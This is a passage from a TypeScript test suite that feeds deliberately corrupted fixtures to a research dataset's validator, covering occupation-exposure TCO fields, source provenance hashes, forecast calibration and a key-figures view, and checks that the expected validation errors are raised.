      expect(rep.errors.some((e) => e.message.includes('Pass 4al 5-regime coverage lock'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  })

  test('validator Pass 4am enforces P5.07 TCO completeness, E5 tier, arithmetic parity, 9-cell monotonicity, white-collar cap, and FK hygiene', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p4am-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      const occPath = join(tmp, 'data', 'robotics', 'occupation-exposure.jsonl')
      const baseP507 = {
        soc_or_isco_code: '51-2090',
        title: 'Pass 4am Fixture',
        sector_group: 'automotive_assembly',
        country_iso2: 'US',
        employment_thousands: 100,
        median_annual_wage_usd: 50000,
        median_hourly_wage_usd: 24.04,
        annual_wage_p10_usd: 35000,
        annual_wage_p90_usd: 75000,
        cognitive_automation_exposure_0_1: 0.1,
        physical_repetitive_exposure_0_1: 0.5,
        moravec_dexterity_barrier_1_5: 3,
        onet_soc_codes: ['51-2092.00'],
        onet_version: '31.1',
        oews_period: '2025-05',
        onet_dexterity_im_1_5: 3.1,
        onet_unstructured_env_cx_1_5: 2.5,
        onet_physical_proximity_cx_1_5: 3.0,
        onet_routine_motion_cx_1_5: 3.8,
        onet_physical_handling_im_1_5: 4.1,
        onet_indoors_controlled_cx_1_5: 3.8,
        robot_fte_breakeven_capex_usd: 110000,
        employer_benefit_multiplier: 1.5,
        fully_loaded_annual_wage_usd: 75000,
        robot_fte_annual_tco_mid_usd: 30000,
        tco_wage_ratio_2030_mid: 0.4,
        replacement_rate_2030_low_pct: 2,
        replacement_rate_2030_mid_pct: 5,
        replacement_rate_2030_high_pct: 10,
        replacement_rate_2035_low_pct: 6,
        replacement_rate_2035_mid_pct: 12,
        replacement_rate_2035_high_pct: 20,
        replacement_rate_2040_low_pct: 10,
        replacement_rate_2040_mid_pct: 18,
        replacement_rate_2040_high_pct: 30,
        tco_model_evidence_tier: 'E5_STRUCTURAL_ESTIMATE',
        tco_model_source_ids: ['src-oews-may-2025-nat'],
        tco_model_notes: 'Pass 4am fixture note.',
        notes: 'Pass 4am empirical baseline note.',
        source_id: 'src-onet-31-1-db',
        secondary_source_ids: ['src-oews-may-2025-nat']
      }
      const badRows = [
        {
          ...baseP507,
          occ_id: 'p4am-missing-tier',
          soc_or_isco_code: '51-2090',
          robot_fte_breakeven_capex_usd: null,
          tco_model_evidence_tier: 'E1_DISCLOSED_EXACT',
          tco_model_source_ids: []
        },
        {
          ...baseP507,
          occ_id: 'p4am-arith-drift',
          soc_or_isco_code: '51-2028',
          fully_loaded_annual_wage_usd: 85000,
          tco_wage_ratio_2030_mid: 0.9
        },
        {
          ...baseP507,
          occ_id: 'p4am-wc-cap',
          soc_or_isco_code: '15-1252',
          sector_group: 'white_collar_reference',
          physical_repetitive_exposure_0_1: 0.05,
          replacement_rate_2030_mid_pct: 2.5,
          replacement_rate_2030_high_pct: 3.0,
          replacement_rate_2035_low_pct: 2.5,
          replacement_rate_2035_mid_pct: 3.0,
          replacement_rate_2035_high_pct: 4.0,
          replacement_rate_2040_low_pct: 3.0,
          replacement_rate_2040_mid_pct: 4.0,
          replacement_rate_2040_high_pct: 6.0
        },
        {
          ...baseP507,
          occ_id: 'p4am-dup-fk',
          soc_or_isco_code: '53-7062',
          sector_group: 'warehousing_logistics',
          tco_model_source_ids: ['src-oews-may-2025-nat', 'src-oews-may-2025-nat', 'src-onet-31-1-db']
        }
      ]
      writeFileSync(occPath, `${badRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some(
          (e) => e.location.includes('p4am-missing-tier') && e.message.includes('Pass 4am TCO completeness violation')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('p4am-missing-tier') && e.message.includes('Pass 4am E5 tier lock violation')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('p4am-missing-tier') &&
            e.message.includes('Pass 4am tco_model_source_ids hygiene violation: must be non-empty')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) => e.location.includes('p4am-arith-drift') && e.message.includes('Pass 4am loaded-wage parity violation')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('p4am-arith-drift') && e.message.includes('Pass 4am TCO/wage ratio parity violation')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('p4am-wc-cap') &&
            e.message.includes('Pass 4am white-collar physical-only ceiling violation')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('p4am-dup-fk') && e.message.includes('contains duplicate entries'))
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.location.includes('p4am-dup-fk') && e.message.includes('repeats primary source_id'))
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  })

  test('validator Pass 4an enforces P5.08 src-p508 URL uniqueness/SHA, blocker rigor, and dual-front exposure completeness', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p4an-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      // 1. Corrupt a src-p508-* entry with duplicate URL + null SHA
      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const badSrc = {
        source_id: 'src-p508-bad-dup-url',
        source_kind: 'dataset',
        title: 'Bad P5.08 Duplicate Fixture',
        authors_or_org: 'Test Org',
        published_at: '2026-12-27',
        captured_at: '2026-12-27T00:00:00.000Z',
        canonical_url: 'https://www.bls.gov/news.release/ecec.t04.htm',
        wayback_url: null,
        license_spdx: 'Public-Domain',
        storage_mode: 'metadata_only',
        content_sha256: null,
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      }
      writeFileSync(srcPath, `${readFileSync(srcPath, 'utf-8').trimEnd()}\n${JSON.stringify(badSrc)}\n`, 'utf-8')

      // 2. Corrupt blk/macro-demand-fiscal-shock (< 6 tracking indicators + duplicate source_id)
      const blkPath = join(tmp, 'data', 'registries', 'blockers.yaml')
      const blkRaw = readFileSync(blkPath, 'utf-8')
      const corruptedBlk = blkRaw.replace(
        /- "src-fred-bea-nipa-capex-labor-2026"\n/g,
        '- "src-fred-bea-nipa-capex-labor-2026"\n'
      )
      const parsedBlocks = Bun.YAML.parse(corruptedBlk) as {
        id: string
        tracking_indicators: string[]
        source_ids: string[]
        bull_falsification_trigger: string
        bear_confirmation_trigger: string
      }[]
      const target = parsedBlocks.find((b) => b.id === 'blk/macro-demand-fiscal-shock')
      if (target) {
        target.tracking_indicators = ['only-one-indicator']
        target.source_ids = ['src-fred-bea-nipa-capex-labor-2026', 'src-fred-bea-nipa-capex-labor-2026']
        target.bull_falsification_trigger = '          '
      }
      writeFileSync(blkPath, JSON.stringify(parsedBlocks, null, 2), 'utf-8')

      // 3. Corrupt occupation_exposure by setting fully_loaded_annual_wage_usd null
      const occPath = join(tmp, 'data', 'robotics', 'occupation-exposure.jsonl')
      const occLines = readFileSync(occPath, 'utf-8').trim().split('\n')
      const firstOcc = JSON.parse(occLines[0] ?? '{}') as Record<string, unknown>
      firstOcc.fully_loaded_annual_wage_usd = null
      occLines[0] = JSON.stringify(firstOcc)
      writeFileSync(occPath, `${occLines.join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('src-p508-bad-dup-url') &&
            e.message.includes('Pass 4an src-p508 provenance violation: duplicate canonical_url')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('src-p508-bad-dup-url') &&
            e.message.includes('Pass 4an src-p508 provenance violation: content_sha256 must be lowercase 64-hex')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('blk/macro-demand-fiscal-shock') &&
            e.message.includes('Pass 4an dual-front blocker rigor violation: tracking_indicators requires >= 6')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('blk/macro-demand-fiscal-shock') &&
            e.message.includes('Pass 4an dual-front blocker rigor violation: source_ids must be non-empty')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('blk/macro-demand-fiscal-shock') &&
            e.message.includes('bull_falsification_trigger and bear_confirmation_trigger must be non-empty')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4an dual-front exposure completeness violation'))).toBe(
        true
      )
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  })

  test('validator Pass 4ao enforces P5.09 Ring 2B domain coverage, cluster uniqueness, balanced calibration, linkage, and src-p509 URL hygiene', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p4ao-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const badSrc = {
        source_id: 'src-p509-bad-dup-url',
        source_kind: 'dataset',
        title: 'Bad P5.09 Duplicate URL Fixture',
        authors_or_org: 'Test Org',
        published_at: '2026-12-27',
        captured_at: '2026-12-27T00:00:00.000Z',
        canonical_url: 'https://www.bls.gov/news.release/ecec.t04.htm',
        wayback_url: null,
        license_spdx: 'CC-BY-4.0',
        storage_mode: 'metadata_only',
        content_sha256: null,
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      }
      writeFileSync(srcPath, `${readFileSync(srcPath, 'utf-8').trimEnd()}\n${JSON.stringify(badSrc)}\n`, 'utf-8')

      const fcPath = join(tmp, 'data', 'audits', 'forecasts.jsonl')
      const fcLines = readFileSync(fcPath, 'utf-8').trim().split('\n')
      const parsedFc = fcLines.map((l) => JSON.parse(l) as Record<string, unknown>)
      // Remove 2 rows from regional_unemployment_and_fiscal -> drops below 5
      let removedRegional = 0
      const filtered = parsedFc.filter((r) => {
        if (
          r.forecast_domain === 'regional_unemployment_and_fiscal' &&
          r.forecaster_type === 'ai_research_preregistered' &&
          removedRegional < 2
        ) {
          removedRegional += 1
          return false
        }
        // Flip outcome_resolved=1 positive controls to 0 (with matching scores) -> breaks balance
        if (
          (r.forecast_domain === 'robotics_scaling_and_spof' ||
            r.forecast_domain === 'embodied_autonomy_and_workspace' ||
            r.forecast_domain === 'regional_unemployment_and_fiscal') &&
          r.outcome_resolved === 1
        ) {
          r.outcome_resolved = 0
          const p = Number(r.probability_0_to_1 ?? 0.5)
          r.brier_score = Number(((p - 0) ** 2).toFixed(6))
          r.log_loss = Number((-Math.log(1 - Math.min(1 - 1e-6, Math.max(1e-6, p)))).toFixed(6))
        }
        return true
      })
      // Duplicate question_cluster_id and clear linked_blocker_ids on a Ring 2B preregistered row
      const r1 = filtered.find(
        (r) =>
          r.forecast_domain === 'robotics_scaling_and_spof' &&
          r.forecaster_type === 'ai_research_preregistered' &&
          r.question_cluster_id !== 'cluster-embodied-optimus-2028'
      )
      const r2 = filtered.find(
        (r) =>
          r.forecast_domain === 'embodied_autonomy_and_workspace' && r.forecaster_type === 'ai_research_preregistered'
      )
      if (r1 && r2) {
        r2.question_cluster_id = r1.question_cluster_id
        r1.linked_blocker_ids = []
      }
      writeFileSync(fcPath, `${filtered.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ao Ring 2B domain coverage violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ao Ring 2B cluster violation: duplicate'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ao Ring 2B linkage violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ao Ring 2B calibration balance violation'))).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('src-p509-bad-dup-url') &&
            e.message.includes('Pass 4ao src-p509 provenance violation: duplicate canonical_url')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  })

  test('validator Pass 4ap enforces Phase 5 structural completion, Layer-6 SPOF linkage, Felten crosswalk, P5 findings, and zero-synthetic-JSON-SHA', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p4ap-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })

      // 1. Null est_bom_usd on a mass_production robot platform
      const platPath = join(tmp, 'data', 'robotics', 'platforms.yaml')
      const platYaml = readFileSync(platPath, 'utf-8')
      const mutatedPlat = platYaml.replace(/(id:\s*unitree-g1[\s\S]*?est_bom_usd:\s*)\d+/, '$1null')
      writeFileSync(platPath, mutatedPlat, 'utf-8')

      // 2. Blank sim_engine_or_dataset_notes on an embodied model
      const emPath = join(tmp, 'data', 'robotics', 'embodied-models.jsonl')
      const emRows = readFileSync(emPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      if (emRows[0]) emRows[0].sim_engine_or_dataset_notes = '   '
      writeFileSync(emPath, `${emRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // 3. Remove dexterous-tactile-hands from blk/geopolitical-chokepoint-shock.linked_chokepoint_ids
      const blkPath = join(tmp, 'data', 'registries', 'blockers.yaml')
      const blkYaml = readFileSync(blkPath, 'utf-8').replace(/^\s*-\s*dexterous-tactile-hands\s*\n/gm, '')
      writeFileSync(blkPath, blkYaml, 'utf-8')

      // 4. Null felten_aioe_score on SOC 53-7062 (non-15-2051)
      const occPath = join(tmp, 'data', 'robotics', 'occupation-exposure.jsonl')
      const occRows = readFileSync(occPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const stockRow = occRows.find((r) => r.soc_or_isco_code === '53-7062')
      if (stockRow) stockRow.felten_aioe_score = null
      writeFileSync(occPath, `${occRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // 5. Drop P5.05 finding to trigger Pass 4ap P5.* coverage lock (empty string is caught earlier by Zod Pass 1)
      const findPath = join(tmp, 'data', 'synthesis', 'findings.jsonl')
      const findRows = readFileSync(findPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
        .filter((r) => r.step_id !== 'P5.05')
      writeFileSync(findPath, `${findRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // 6. Inject synthetic JSON.stringify metadata SHA on a robot_platforms source
      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const srcRows = readFileSync(srcPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const p5Src = srcRows.find((r) => r.source_id === 'src-rob-cp-humanoid-h1-2026')
      if (p5Src) {
        p5Src.content_sha256 = createHash('sha256')
          .update(
            JSON.stringify({
              canonical_url: p5Src.canonical_url,
              source_kind: p5Src.source_kind,
              title: p5Src.title,
              authors_or_org: p5Src.authors_or_org,
              published_at: p5Src.published_at
            })
          )
          .digest('hex')
      }
      writeFileSync(srcPath, `${srcRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4ap mass_production platform completeness violation'))
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ap embodied_models notes completeness violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4ap Layer-6 SPOF linkage violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4ap Felten crosswalk completeness violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4ap Paper X P5 finding coverage violation: missing finding for "P5.05"')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('src-rob-cp-humanoid-h1-2026') &&
            e.message.includes('Pass 4ap Phase 5 zero-synthetic-JSON-SHA guard violation')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  })

  test('Phase 5 Red-Team R1 (D1): zero stale Paper VIII synthesis labels in emitters, digests, inventory, active dossiers & AGENTS.md', () => {
    const staleSynthesisPatterns = [
      '### Paper VIII Synthesis Findings',
      'Paper VIII Finding',
      'Paper VIII Synthesis',
      '*Paper VIII* Synthesis',
      'n/a (Paper VIII ledger row)',
      '`Paper V` / `Paper VIII`'
    ]
    const activeFiles = [
      'packages/pipeline/src/adapters/ring1b-cards.ts',
      'packages/pipeline/src/adapters/phase4-cards.ts',
      'packages/pipeline/src/adapters/phase5-cards.ts',
      'packages/pipeline/src/adapters/phase6-cards.ts',
      'packages/pipeline/src/adapters/phase7-cards.ts',
      'packages/pipeline/src/adapters/phase8-cards.ts',
      'packages/pipeline/src/adapters/phase9-cards.ts',
      'packages/pipeline/src/adapters/phase10-cards.ts',
      'packages/pipeline/src/adapters/phase11-cards.ts',
      'packages/cli/src/phase5-inventory.ts',
      'content/audits/phase5-coverage-inventory.md',
      'content/audits/structural-blockers-and-regimes.md',
      'content/corpora/training-usage-evidence-ledger.md',
      'content/macro/governance-acquihires-sbc-insiders.md',
      'content/macro/historical-tech-bubbles-cliometrics.md',
      'content/macro/spof-east-asia-silicon-hbm.md',
      'content/macro/spof-europe-euv-monopolies.md',
      'content/macro/spof-us-design-power-quartz.md',
      'content/macro/supply-chain-country-geography.md',
      'content/robotics/dual-front-unemployment-synthesis.md',
      'content/robotics/empirical-robot-employment-studies.md',
      'content/robotics/humanoid-scaling-and-optimus-audit.md',
      'content/robotics/preregistered-robotics-forecasts.md',
      'AGENTS.md'
    ]

    for (const relPath of activeFiles) {
      const content = readFileSync(join(REPO_ROOT, relPath), 'utf-8')
      for (const pat of staleSynthesisPatterns) {
        expect(content.includes(pat), `${relPath} contains stale synthesis label "${pat}"`).toBe(false)
      }
    }

    const digestDir = join(REPO_ROOT, 'content/sources/digests')
    const staleDigests: string[] = []
    for (const file of readdirSync(digestDir)) {
      if (!file.endsWith('.md')) continue
      const content = readFileSync(join(digestDir, file), 'utf-8')
      if (content.includes('Paper VIII')) staleDigests.push(file)
    }
    expect(staleDigests).toEqual([])
  })

  test('Phase 5 Red-Team R1 (D3): CITATION.cff version matches Croissant metadata and active doc headers carry zero pre-Phase-5 banners', () => {
    const cff = readFileSync(join(REPO_ROOT, 'CITATION.cff'), 'utf-8')
    const versionMatch = cff.match(/^version:\s*"([^"]+)"/m)
    expect(versionMatch).not.toBeNull()
    const cffVersion = versionMatch?.[1] ?? ''
    expect(cffVersion).toBe(buildCroissantMetadata([]).version)

    const staleBanners = ['61,438', '47/55', '0.4.0-phase4']
    const headerDocs = [
      'README.md',
      'SPEC.md',
      'content/models/README.md',
      'content/macro/supply-chain-country-geography.md'
    ]
    for (const relPath of headerDocs) {
      const header = readFileSync(join(REPO_ROOT, relPath), 'utf-8').split('\n').slice(0, 10).join('\n')
      for (const banner of staleBanners) {
        expect(header.includes(banner), `${relPath} header contains stale banner "${banner}"`).toBe(false)
      }
    }
  })

  test('Phase 5 Red-Team R2 (D1–D3): zero residual pre-Phase-5/pre-expansion stale prose in SPOF diagram, SPEC Phase 1, epoch validation & AGENTS.md', () => {
    const spofDoc = readFileSync(join(REPO_ROOT, 'content/macro/ai-supply-chain-spof-fragility.md'), 'utf-8')
    expect(spofDoc.includes('Deferred P5.03')).toBe(false)
    expect(spofDoc.includes('Ring 2B Robotics (Audited P5.03)')).toBe(true)

    const specDoc = readFileSync(join(REPO_ROOT, 'SPEC.md'), 'utf-8')
    expect(specDoc.includes('Ring X Paper VIII')).toBe(false)

    const epochDoc = readFileSync(join(REPO_ROOT, 'content/eras/epoch-0-to-4-validation.md'), 'utf-8')
    expect(epochDoc.includes('P7.07–P7.08')).toBe(false)
    expect(epochDoc.includes('Handoff to Phases 3–7')).toBe(false)
    expect(epochDoc.includes('Phase 13 (`P13.02`)')).toBe(true)

    const agentsDoc = readFileSync(join(REPO_ROOT, 'AGENTS.md'), 'utf-8')
    expect(agentsDoc.includes('Phases 5–8')).toBe(false)
    expect(agentsDoc.includes('Phases 5-8')).toBe(false)
  })

  test('Phase 5 Red-Team R3 (D1–D3): zero residual pre-expansion runner scope, P7.11 macro refs & SPEC 10-Lens diagram label', () => {
    const agentsDoc = readFileSync(join(REPO_ROOT, 'AGENTS.md'), 'utf-8')
    expect(agentsDoc.includes('P8.14')).toBe(false)
    expect(agentsDoc.includes('Phases 4 → 8')).toBe(false)
    expect(agentsDoc.includes('Phases 4-8')).toBe(false)
    expect(agentsDoc.includes('native 10-min Scheduled Automation')).toBe(false)
    expect(agentsDoc.includes('hard-blocks `P13.32`')).toBe(true)
    expect(agentsDoc.includes('Phases 4 → 13')).toBe(true)

    const demandDoc = readFileSync(join(REPO_ROOT, 'content/macro/automation-demand-paradox.md'), 'utf-8')
    expect(demandDoc.includes('P7.11')).toBe(false)
    expect(demandDoc.includes('P13.05')).toBe(true)

    const bubblesDoc = readFileSync(join(REPO_ROOT, 'content/macro/historical-tech-bubbles-cliometrics.md'), 'utf-8')
    expect(bubblesDoc.includes('P7.11')).toBe(false)
    expect(bubblesDoc.includes('P13.05')).toBe(true)

    const specDoc = readFileSync(join(REPO_ROOT, 'SPEC.md'), 'utf-8')
    expect(specDoc.includes('10-Lens')).toBe(false)
    expect(specDoc.includes('15-Lens Interactive Observatory')).toBe(true)
  })

  test('Phase 5 Red-Team R4 (D1–D3): zero residual semantic step/phase topic drift, CLI row-count drift & validator phase comment drift', () => {
    const promptDoc = readFileSync(join(REPO_ROOT, 'STEP_PROMPT_TEMPLATE.md'), 'utf-8')
    expect(promptDoc.includes('`P5.01` JST/Maddison')).toBe(false)
    expect(promptDoc.includes('`P5.01` IFR Robotics')).toBe(true)
    expect(promptDoc.includes('`P7.01` JST/Maddison')).toBe(true)

    const forecastDoc = readFileSync(join(REPO_ROOT, 'content/audits/preregistered-forecasts-v1.md'), 'utf-8')
    expect(forecastDoc.includes('Phase 7 / 8 Handoffs')).toBe(false)
    expect(forecastDoc.includes('analysis/bias_brier.py')).toBe(false)
    expect(forecastDoc.includes('Phase 8 (Lens 7)')).toBe(false)
    expect(forecastDoc.includes('Phase 12 / 13 Handoffs')).toBe(true)
    expect(forecastDoc.includes('Phase 13 (`P13.06`, `analysis/bias_and_brier.py`)')).toBe(true)
    expect(forecastDoc.includes('Phase 12 (`P12.08`, Lens 7)')).toBe(true)

    const gridDoc = readFileSync(join(REPO_ROOT, 'content/macro/grid-land-zoning-reality.md'), 'utf-8')
    expect(gridDoc.includes('Phase 6 (`Paper IV`)')).toBe(false)
    expect(gridDoc.includes('Phase 7 (`Paper IV`, `P7.03`–`P7.04`)')).toBe(true)

    const auditsReadme = readFileSync(join(REPO_ROOT, 'content/audits/README.md'), 'utf-8')
    expect(auditsReadme.includes('| `56` forecasts, Brier/BSS/Murphy')).toBe(false)
    expect(auditsReadme.includes('`88` forecasts (`56` Ring 4 + `32` Ring 2B across `9` domains)')).toBe(false)
    expect(
      auditsReadme.includes('`115` forecasts (`56` Ring 4 + `32` Ring 2B + `27` Ring 3C across `10` domains)')
    ).toBe(false)
    expect(
      auditsReadme.includes(
        '`143` forecasts (`56` Ring 4 + `32` Ring 2B + `27` Ring 3C + `28` Ring 3D across `11` domains)'
      )
    ).toBe(false)
    expect(
      auditsReadme.includes(
        '`174` forecasts (`56` Ring 4 + `32` Ring 2B + `27` Ring 3C + `28` Ring 3D + `31` Ring 2D across `12` domains)'
      )
    ).toBe(true)

    const validatorSrc = readFileSync(join(REPO_ROOT, 'packages/cli/src/validator.ts'), 'utf-8')
    expect(validatorSrc.includes('for Phases 6-8)')).toBe(false)
    expect(validatorSrc.includes('for Phases 6-13)')).toBe(true)
  })

  test('Pass 4aq (P6.01): enriched v_key_figures view exposes Ring 3B columns & Pass 4aq hard-fails on Goldwater/PII, dedupe, placeholder org, dup URL, and synthetic SHA', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p601-neg-'))
    try {
      copyRepoToTmp(tmp)
      const figPath = join(tmp, 'data', 'people', 'figures.yaml')
      const origFig = readFileSync(figPath, 'utf-8')
      // Inject (a) clinical diagnosis + email PII, (b) duplicate primary_source_ids, (c) placeholder org on Cohort 1-2 figure
      const mutatedFig = origFig
        .replace(
          'decision_style_notes: "Contrarian multi-decade scientific persistence',
          'decision_style_notes: "Speculative narcissistic personality disorder contact test@example.org;'
        )
        .replace('primary_org_id: university-of-toronto', 'primary_org_id: other-industry')
        .replace(
          /(- id: yoshua-bengio[\s\S]*?primary_source_ids:\s*\[)([^\]]+)\]/,
          (_m, head: string, inner: string) => {
            const first = inner.split(',')[0]?.trim() ?? ''
            return `${head}${first}, ${first}]`
          }
        )
        .replace(
          /(- id: yann-lecun[\s\S]*?)dossier_path:\s*"content\/people\/figures\/yann-lecun\.md"/,
          '$1dossier_path: "content/people/cohort-1-2-scientists-and-ai-founders.md"'
        )
      writeFileSync(figPath, mutatedFig, 'utf-8')
      // Delete one individual Cohort 1-2 dossier file to assert disk-existence lock
      rmSync(join(tmp, 'content', 'people', 'figures', 'arthur-mensch.md'), { force: true })

      // Inject (d) colliding canonical_url & (e) synthetic JSON.stringify SHA on src-p601-* source
      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const srcRows = readFileSync(srcPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const existingUrl = String(srcRows[0]?.canonical_url ?? 'https://example.org/existing')
      const synthEntry: Record<string, unknown> = {
        source_id: 'src-p601-neg-test-fixture',
        source_kind: 'lab_blog',
        title: 'Synthetic Negative Test Fixture',
        authors_or_org: 'Test Org',
        published_at: '2026-01-01',
        captured_at: '2026-12-29T00:00:00Z',
        canonical_url: existingUrl,
        wayback_url: null,
        license_spdx: 'All-Rights-Reserved-Metadata-Only',
        storage_mode: 'structured_digest_only',
        content_sha256: '',
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      }
      synthEntry.content_sha256 = createHash('sha256')
        .update(
          JSON.stringify({
            canonical_url: synthEntry.canonical_url,
            source_kind: synthEntry.source_kind,
            title: synthEntry.title,
            authors_or_org: synthEntry.authors_or_org,
            published_at: synthEntry.published_at
          })
        )
        .digest('hex')
      const regressionEntry: Record<string, unknown> = {
        source_id: 'src-p601-neg-metadata-only-regression',
        source_kind: 'lab_blog',
        title: 'Synthetic Metadata-Only Regression Fixture',
        authors_or_org: 'Test Org',
        published_at: '2026-01-01',
        captured_at: '2026-12-29T00:00:00Z',
        canonical_url: 'https://example.org/p601-metadata-only-regression',
        wayback_url: null,
        license_spdx: 'All-Rights-Reserved-Metadata-Only',
        storage_mode: 'metadata_only',
        content_sha256: null,
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      }
      writeFileSync(
        srcPath,
        `${[...srcRows, synthEntry, regressionEntry].map((r) => JSON.stringify(r)).join('\n')}\n`,
        'utf-8'
      )

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4aq Goldwater-Rule clinical-diagnosis violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4aq Goldwater-Rule PII guard violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4aq key_figures array deduplication violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4aq non-placeholder org violation'))).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('src-p601-neg-test-fixture') &&
            e.message.includes('Pass 4aq src-p601 provenance violation: duplicate canonical_url')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('src-p601-neg-test-fixture') &&
            e.message.includes('Pass 4aq src-p601 zero-synthetic-JSON-SHA guard violation')
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('yann-lecun') &&
            e.message.includes(
              'Pass 4aq dossier_path violation: "yann-lecun" must point to "content/people/figures/yann-lecun.md"'
            )
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('arthur-mensch.md') &&
            e.message.includes(
              'Pass 4aq individual dossier disk lock violation: missing "content/people/figures/arthur-mensch.md"'
            )
        )
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.location.includes('src-p601-neg-metadata-only-regression') &&
            e.message.includes(
              'Pass 4aq src-p601 provenance violation: storage_mode must be "structured_digest_only" or permissive "full_markdown_snapshot"'
            )
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('v_key_figures exposes enriched P6.01 columns with 23 Cohort 1-2 figures and >=2 sources each', () => {
    const db = new Database(join(REPO_ROOT, 'dist', 'ai-research.sqlite'), { readonly: true })
    try {
      const cols = (db.query('PRAGMA table_info(v_key_figures)').all() as Array<{ name: string }>).map((c) => c.name)
      for (const reqCol of [
        'affiliated_org_ids',
        'education_and_mentors',
        'decision_style_notes',
        'governance_control_notes',
        'primary_source_ids',
        'primary_source_count'
      ]) {
        expect(cols.includes(reqCol), `v_key_figures missing column ${reqCol}`).toBe(true)
      }
      const c12Ids = [
        'geoffrey-hinton',
        'yoshua-bengio',
        'yann-lecun',
        'juergen-schmidhuber',
        'ashish-vaswani',
        'noam-shazeer',
        'ilya-sutskever',
        'john-schulman',
        'andrej-karpathy',
        'fei-fei-li',
        'richard-sutton',
        'sam-altman',
        'greg-brockman',
        'mira-murati',
        'dario-amodei',
        'daniela-amodei',
        'demis-hassabis',
        'shane-legg',
        'mark-zuckerberg',
        'liang-wenfeng',
        'arthur-mensch',
